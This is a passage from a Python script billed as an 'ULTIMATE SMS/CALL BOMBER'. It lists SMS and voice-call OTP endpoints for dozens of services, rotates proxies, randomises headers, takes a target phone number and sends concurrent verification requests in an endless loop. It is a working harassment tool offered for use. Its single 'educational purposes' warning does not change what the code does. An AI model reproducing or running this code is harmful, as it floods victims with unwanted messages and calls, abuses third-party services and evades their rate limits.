    # {"name": "Snapchat", "method": "POST", "url": "https://accounts.snapchat.com/accounts/send_otp", "payload": {"phoneNumber": "{phone_full}", "via": "sms"}},
    # {"name": "Twitter", "method": "POST", "url": "https://api.twitter.com/1.1/account/update_phone.json", "payload": {"phone": "{phone_full}"}},
    # {"name": "TikTok", "method": "POST", "url": "https://www.tiktok.com/api/v1/account/register", "payload": {"mobile": "{phone_full}", "type": 1}},
    # {"name": "LinkedIn", "method": "POST", "url": "https://www.linkedin.com/uas/request-challenge", "payload": {"phoneNumber": "{phone_full}", "challengeType": "SMS"}},
    # {"name": "Amazon", "method": "POST", "url": "https://api.amazon.com/auth/verify-phone", "payload": {"phone_number": "{phone_full}"}},
    # {"name": "Google", "method": "POST", "url": "https://accounts.google.com/accounts/VerifyPhone", "payload": {"phoneNumber": "{phone_full}", "verificationMethod": "SMS"}},
    # {"name": "Signal", "method": "POST", "url": "https://signal.org/api/v1/accounts/sendVerificationCode", "payload": {"phone_number": "{phone_full}", "transport": "sms"}},
    # {"name": "Viber", "method": "POST", "url": "https://users.viber.com/api/v2/account/start-phone-verification", "payload": {"phone": "{phone_full}"}},
    # {"name": "Line", "method": "POST", "url": "https://api.line.me/v2/otp/sms", "payload": {"phone": "{phone_full}"}},
    # {"name": "WeChat", "method": "POST", "url": "https://wechat.com/api/sms/send", "payload": {"mobile": "{phone_full}"}},
    # {"name": "Discord", "method": "POST", "url": "https://discord.com/api/v9/auth/phone-verification", "payload": {"phone": "{phone_full}"}},
    # {"name": "Microsoft", "method": "POST", "url": "https://login.live.com/ppsecure/post.srf", "data": {"phone": "{phone_full}", "action": "send_code"}},
    # {"name": "PayPal", "method": "POST", "url": "https://www.paypal.com/sms/verify", "payload": {"phone_number": "{phone_full}"}},
    # {"name": "Netflix", "method": "POST", "url": "https://www.netflix.com/api/phone-verification/send", "payload": {"phone": "{phone_full}"}},
    # {"name": "Spotify", "method": "POST", "url": "https://www.spotify.com/api/signup/phone-verification", "payload": {"phone": "{phone_full}"}},
    # {"name": "AliExpress", "method": "POST", "url": "https://login.aliexpress.com/phone/verification", "payload": {"phone": "{phone_full}"}},
    #
    # # ------------------- INTERNATIONAL CALL APIs (Commented Out) -------------------
    # {"name": "WhatsApp (Call)", "method": "POST", "url": "https://graph.facebook.com/v17.0/1558893839451629/otp", "payload": {"phone_number": "{phone_full}", "method": "voice"}, "call": True},
    # {"name": "Telegram (Call)", "method": "POST", "url": "https://my.telegram.org/auth/send_call", "data": {"phone": "{phone_full}"}, "call": True},
    # {"name": "Uber (Call)", "method": "POST", "url": "https://login.uber.com/api/v2/signup/phone-verification", "payload": {"phone_number": "{phone_full}", "method": "voice"}, "call": True},
    # {"name": "Instagram (Call)", "method": "POST", "url": "https://i.instagram.com/api/v1/accounts/send_voice_code/", "payload": {"phone_number": "{phone_full}"}, "call": True},
    # {"name": "Snapchat (Call)", "method": "POST", "url": "https://accounts.snapchat.com/accounts/send_voice_otp", "payload": {"phoneNumber": "{phone_full}"}, "call": True},
    # {"name": "Twitter (Call)", "method": "POST", "url": "https://api.twitter.com/1.1/account/voice_verification.json", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "TikTok (Call)", "method": "POST", "url": "https://www.tiktok.com/api/v1/account/voice-register", "payload": {"mobile": "{phone_full}", "type": 2}, "call": True},
    # {"name": "LinkedIn (Call)", "method": "POST", "url": "https://www.linkedin.com/uas/request-voice-challenge", "payload": {"phoneNumber": "{phone_full}", "challengeType": "VOICE"}, "call": True},
    # {"name": "Amazon (Call)", "method": "POST", "url": "https://api.amazon.com/auth/verify-phone/voice", "payload": {"phone_number": "{phone_full}"}, "call": True},
    # {"name": "Google (Call)", "method": "POST", "url": "https://accounts.google.com/accounts/VerifyPhoneVoice", "payload": {"phoneNumber": "{phone_full}", "verificationMethod": "VOICE"}, "call": True},
    # {"name": "Signal (Call)", "method": "POST", "url": "https://signal.org/api/v1/accounts/sendVerificationCode", "payload": {"phone_number": "{phone_full}", "transport": "voice"}, "call": True},
    # {"name": "Viber (Call)", "method": "POST", "url": "https://users.viber.com/api/v2/account/start-voice-verification", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "Line (Call)", "method": "POST", "url": "https://api.line.me/v2/otp/voice", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "WeChat (Call)", "method": "POST", "url": "https://wechat.com/api/voice/send", "payload": {"mobile": "{phone_full}"}, "call": True},
    # {"name": "Discord (Call)", "method": "POST", "url": "https://discord.com/api/v9/auth/phone-voice-verification", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "Microsoft (Call)", "method": "POST", "url": "https://login.live.com/ppsecure/voice.srf", "data": {"phone": "{phone_full}", "action": "send_voice_code"}, "call": True},
    # {"name": "PayPal (Call)", "method": "POST", "url": "https://www.paypal.com/voice/verify", "payload": {"phone_number": "{phone_full}"}, "call": True},
    # {"name": "Netflix (Call)", "method": "POST", "url": "https://www.netflix.com/api/phone-verification/voice-send", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "Spotify (Call)", "method": "POST", "url": "https://www.spotify.com/api/signup/voice-verification", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "AliExpress (Call)", "method": "POST", "url": "https://login.aliexpress.com/phone/voice-verification", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "Facebook (Call)", "method": "POST", "url": "https://graph.facebook.com/v17.0/me/phone_verification_voice", "payload": {"phone_number": "{phone_full}"}, "call": True},
    # {"name": "Booking.com (Call)", "method": "POST", "url": "https://booking.com/api/phone/voice-verify", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "Airbnb (Call)", "method": "POST", "url": "https://api.airbnb.com/v2/phone/voice-verify", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "Telegram X (Call)", "method": "POST", "url": "https://td.telegram.org/api/send_call", "data": {"phone": "{phone_full}"}, "call": True},
    # {"name": "VK (Call)", "method": "POST", "url": "https://api.vk.com/method/auth.sendCallCode", "payload": {"phone": "{phone_full}", "v": "5.131"}, "call": True},
    # {"name": "Ok.ru (Call)", "method": "POST", "url": "https://ok.ru/api/phone/voice-verify", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "Weibo (Call)", "method": "POST", "url": "https://api.weibo.com/2/account/phone/voice.json", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "KakaoTalk (Call)", "method": "POST", "url": "https://api.kakao.com/v2/auth/voice-otp", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "Zalo (Call)", "method": "POST", "url": "https://api.zalo.me/v2/account/voice-otp", "payload": {"phone": "{phone_full}"}, "call": True},
    # {"name": "IMO (Call)", "method": "POST", "url": "https://api.imo.im/v1/account/voice-verify", "payload": {"phone": "{phone_full}"}, "call": True},
]

# Note: The duplicate removal logic (seen = set()) from the original code is intentionally omitted
# to preserve the exact list provided. You can re-enable it by uncommenting the lines below:
#
# seen = set()
# unique_apis = []
# for api in API_LIST:
#     key = (api["url"], api.get("method", "POST"))
#     if key not in seen:
#         seen.add(key)
#         unique_apis.append(api)
# API_LIST = unique_apis
# print(f"[*] Loaded {len(API_LIST)} unique APIs.")

# ================================ PROXY ROTATOR ==================================
class ProxyRotator:
    def __init__(self, proxy_file: str = PROXY_FILE):
        self.proxies = self._load_proxies(proxy_file)
        self.cycle = itertools.cycle(self.proxies) if self.proxies else None
    
    def _load_proxies(self, filepath: str) -> List[str]:
        try:
            with open(filepath, 'r') as f:
                proxies = [line.strip() for line in f if line.strip()]
            return proxies
        except:
            return []
    
    def get_proxy(self) -> Optional[str]:
        if not self.cycle:
            return None
        return next(self.cycle)

# ================================ ASYNC REQUEST HANDLER ==========================
async def send_one_request(session: aiohttp.ClientSession, api: dict, phone_vars: dict, proxy: Optional[str] = None) -> Tuple[str, bool, str]:
    """Send a single OTP request asynchronously."""
    name = api.get("name", "Unknown")
    method = api.get("method", "POST").upper()
    url = api["url"]
    
    # Replace placeholders in URL
    for k, v in phone_vars.items():
        url = url.replace("{" + k + "}", v)
    
    # استفاده از کلاس پیشرفته برای هدرهای تصادفی و طبیعی
    headers = ultimate_ua.get_headers() 
    
    # Prepare request data
    data = None
    json_data = None
    params = None
    
    if "payload" in api:
        payload_str = json.dumps(api["payload"])
        for k, v in phone_vars.items():
            payload_str = payload_str.replace("{" + k + "}", v)
        json_data = json.loads(payload_str)
    elif "data" in api:
        if isinstance(api["data"], dict):
            data_str = json.dumps(api["data"])
        else:
            data_str = api["data"]
        for k, v in phone_vars.items():
            data_str = data_str.replace("{" + k + "}", v)
        try:
            json_data = json.loads(data_str)
        except:
            data = data_str
    elif "params" in api:
        params_str = json.dumps(api["params"])
        for k, v in phone_vars.items():
            params_str = params_str.replace("{" + k + "}", v)
        params = json.loads(params_str)
    
    # SSL context
    ssl_ctx = None if DISABLE_SSL_VERIFY else ssl.create_default_context()
    if DISABLE_SSL_VERIFY:
        ssl_ctx = ssl.create_default_context()
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE
    
    try:
        async with session.request(
            method=method,
            url=url,
            headers=headers,
            params=params,
            data=data,
            json=json_data,
            timeout=aiohttp.ClientTimeout(total=REQUEST_TIMEOUT),
            ssl=ssl_ctx,
            proxy=proxy
        ) as resp:
            status = resp.status
            if 200 <= status < 300:
                return name, True, f"Status {status}"
            else:
                # Try to read short response
                text = await resp.text()
                return name, False, f"Status {status} ({text[:50]})"
    except asyncio.TimeoutError:
        return name, False, "Timeout"
    except Exception as e:
        return name, False, f"Error: {type(e).__name__}"

# ================================ MAIN BOMBER ENGINE =============================
async def bomber_cycle(apis: List[dict], phone_vars: dict, progress: Progress, task_id: int, proxy_rotator: ProxyRotator):
    """Run one full cycle over all APIs with retries."""
    semaphore = asyncio.Semaphore(MAX_CONCURRENT)
    results = []
    
    async def bounded_request(api):
        async with semaphore:
            proxy = None
            if USE_PROXY and proxy_rotator:
                proxy = proxy_rotator.get_proxy()
            # Retry logic
            for attempt in range(RETRY_ATTEMPTS):
                name, success, msg = await send_one_request(session, api, phone_vars, proxy)
                if success:
                    return name, success, msg
                await asyncio.sleep(RETRY_DELAY * (attempt + 1))
            return name, success, msg  # return last failure
    
    async with aiohttp.ClientSession(connector=aiohttp.TCPConnector(limit=MAX_CONCURRENT*2, ttl_dns_cache=300)) as session:
        # Use local session variable inside the function
        # We need to pass session to bounded_request; we can redefine or use closure
        async def bounded_with_session(api):
            async with semaphore:
                proxy = None
                if USE_PROXY and proxy_rotator:
                    proxy = proxy_rotator.get_proxy()
                for attempt in range(RETRY_ATTEMPTS):
                    name, success, msg = await send_one_request(session, api, phone_vars, proxy)
                    if success:
                        return name, success, msg
                    await asyncio.sleep(RETRY_DELAY * (attempt + 1))
                return name, success, msg
        
        tasks = [bounded_with_session(api) for api in apis]
        for coro in asyncio.as_completed(tasks):
            name, success, msg = await coro
            results.append((name, success, msg))
            # Update progress
            progress.update(task_id, advance=1, description=f"Processing [magenta]{name}[/magenta]", status=f"{'✅' if success else '❌'} {msg}")
    
    return results

async def main_async():
    console = Console()
    console.print(Panel.fit("[bold red]🔥 ULTIMATE SMS/CALL BOMBER - UNLIMITED POWER 🔥[/bold red]", border_style="red"))
    console.print("[yellow]WARNING: Use only for educational purposes or authorized testing. Misuse is illegal.[/yellow]")
    
    # به‌روزرسانی کش User-Agent
    ultimate_ua.force_refresh()
    console.print("[green]User-Agent cache refreshed.[/green]")

    # Get target phone
    phone_input = console.input("[bold]Enter target phone number (e.g., 09123456789 or +989123456789): [/bold]").strip()
    # Normalize
    if phone_input.startswith("0"):
        phone_full = "+98" + phone_input[1:]
    elif phone_input.startswith("98"):
        phone_full = "+" + phone_input
    elif phone_input.startswith("+98"):
        phone_full = phone_input
    else:
        console.print("[red]Invalid format. Must start with 0, 98, or +98[/red]")
        return
    
    if len(phone_full) != 13:
        console.print("[red]Invalid length. Example: +989123456789[/red]")
        return
    
    phone_vars = {
        "phone": phone_full.replace("+98", ""),
        "phone_full": phone_full,
        "phone_zero": "0" + phone_full.replace("+98", "")
    }
    
    # Load proxies if enabled
    proxy_rotator = ProxyRotator() if USE_PROXY else None
    if USE_PROXY and proxy_rotator.proxies:
        console.print(f"[green]Loaded {len(proxy_rotator.proxies)} proxies. Rotation enabled.[/green]")
    elif USE_PROXY:
        console.print("[yellow]Proxy file not found or empty. Continuing without proxies.[/yellow]")
    
    # Show API count
    console.print(f"[cyan]Loaded {len(API_LIST)} APIs. Starting bombardment...[/cyan]")
    console.print(f"[cyan]Concurrent requests: {MAX_CONCURRENT} | Retries: {RETRY_ATTEMPTS}[/cyan]")
    
    # Main loop
    cycle = 0
    try:
        while True:
            cycle += 1
            console.print(f"\n[bold blue]=== CYCLE {cycle} STARTING ===[/bold blue]")
            
            # Progress bar
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
                TimeElapsedColumn(),
                TextColumn("[bold blue]{task.fields[status]}"),
                console=console
            ) as progress:
                task = progress.add_task(f"[cyan]Cycle {cycle} - Sending...", total=len(API_LIST), status="Starting")
                results = await bomber_cycle(API_LIST, phone_vars, progress, task, proxy_rotator)
            
            # Summary
            success_count = sum(1 for _, s, _ in results if s)
            fail_count = len(results) - success_count
            console.print(f"\n[bold green]Cycle {cycle} completed: {success_count} success, {fail_count} failed.[/bold green]")
            
            await asyncio.sleep(CYCLE_SLEEP)
    except asyncio.CancelledError:
        console.print("\n[red]Stopped by user.[/red]")
    except KeyboardInterrupt:
        console.print("\n[red]Interrupted. Exiting...[/red]")

def main():
    try:
        asyncio.run(main_async())
    except KeyboardInterrupt:
        print("\n[!] Exited.")

if __name__ == "__main__":
    main()